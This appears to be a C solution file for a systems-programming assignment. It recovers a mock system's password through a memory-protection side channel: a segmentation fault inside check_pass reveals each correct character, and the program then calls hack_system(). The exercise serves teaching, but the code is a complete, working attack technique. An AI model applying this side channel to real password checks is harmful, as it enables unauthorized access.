/*******************************************************
 User routines file

  You can change anything in this file, just make sure
  that when you have found the password, you call
  hack_system() function on it.

 Password guesser using memory protection

 *******************************************************/

#include <stdio.h>
#include <stdlib.h>
#include <signal.h>
#include <sys/mman.h>
#include <string.h>
#include <unistd.h>
#include <setjmp.h>

// include our "system" header
#include "sysapp.h"

char *buffer;
char *page_start;
int page_size;

sigjmp_buf jumpout;

void handle_SEGV(int sig_num)
{
    siglongjmp(jumpout, 1);
};

//
// This is an example of how to use signals to capture and continue from a
// faulting access to protected memory. You will _not_ need to use this
// function in your solution, but it should serve as an example of how you
// _will_ need to use signals to complete this assignment.
//
int demonstrate_signals()
{
    char *buf = page_start;

    // this call arranges that _if_ there is a SEGV fault in the future
    // (anywhere in the program) then control will transfer directly to this
    // point with sigsetjmp returning 1
    if (sigsetjmp(jumpout, 1) == 1)
        return 1; // we had a SEGV

    signal(SIGSEGV, SIG_DFL);
    signal(SIGSEGV, &handle_SEGV);

    // We will now cause a fault to happen
    *buf = 0;
    return 0;
}

int try_password(char *guess)
{
    if (sigsetjmp(jumpout, 1) == 1)
    {
        return 1; // Segfault occurred - password check progressed beyond current character
    }

    signal(SIGSEGV, &handle_SEGV);

    int result = check_pass(guess);

    // Reset signal handler
    signal(SIGSEGV, SIG_DFL);

    return result ? 2 : 0; // 2 = full password correct, 0 = wrong password
}

int main(int argc, char **argv)
{
    char guess[33];
    char c;
    int ok;
    int len;

    // get the physical page size
    page_size = sysconf(_SC_PAGESIZE);

    //
    // allocate the buffer - we need at least 3 pages
    // (because malloc doesn't give us page aligned data)
    //   Page:   1111111111111111222222222222222233333333333333334444444
    //           ^ buffer        ^page_start                    ^ end of buffer
    //   Prot:   ++++++++++++++++----------------+++++++++++++++++++++++
    //
    buffer = (char *)malloc(3 * page_size);
    if (!buffer)
    {
        perror("malloc failed");
        exit(1);
    };

    // find the page start into buffer
    page_start = buffer + (page_size - ((unsigned long)buffer) % page_size);

    // fix the page start if there is not enough space
    if ((page_start - buffer) <= 32)
        page_start += page_size;

    // prohibit access to the page
    if (mprotect(page_start, page_size, PROT_NONE) == -1)
    {
        perror("mprotect failed");
    };

    //
    // It is not strictly necessary to understand the previous code and
    // there will be no need to modify it.
    //
    // Here is a summary of the situation: page_start points to an address
    // that is unmapped (i.e., if you access the memory at *page_start it
    // will cause a SEGV fault).  Moreover, the 32 characters _before_
    // page_start _are_ guaranteed to be allocated.
    //
    // Finally, this calls a sample function to demonstrate how you should
    // use signals to capture and continue from a faulting access
    // to protected memory.  You can remove this code after you understand it.
    // You will need to use signals in this manner to solve the assignment.
    //
    // if (demonstrate_signals() == 1)
    // {
    //     printf("We caught a page fault\n");
    // }

    // set initial guess to zeros
    // bzero(guess, sizeof(guess));

    //
    // do the guessing (this is where your code goes)
    //   we suggest a loop over the size of the possible
    //   password, each time trying all possible characters
    //
    // if (check_pass(guess))
    // {
    //     printf("Password Found!\n");
    //     hack_system(guess);
    // };

    // Initialize guess with all zeros
    bzero(guess, sizeof(guess));

    // Check the password character by character
    for (int pos = 0; pos < 32; pos++)
    {
        // Try ASCII characters 33-126
        for (c = 33; c <= 126; c++)
        {
            // guess[pos] = candidate character
            // guess[pos+1] = protection page
            char *test_string = page_start - (pos + 1);

            memcpy(test_string, guess, pos);
            test_string[pos] = c;

            // if trying the password segfaults, the first pos+1 characters are correct and it tried to check the next one
            int result = try_password(test_string);

            if (result == 1)
            {
                // Segfault: correct char found
                guess[pos] = c;
                break;
            }
            else if (result == 2)
            {
                // Full password found
                guess[pos] = c;
                hack_system(guess);
                exit(0);
            }
        }
    }

    // add null terminator for password with full length 32
    if (try_password(guess) == 2)
    {
        hack_system(guess);
        exit(0);
    }

    printf("Could not get the password!  Last guess was %s\n", guess);
    return 1;
};
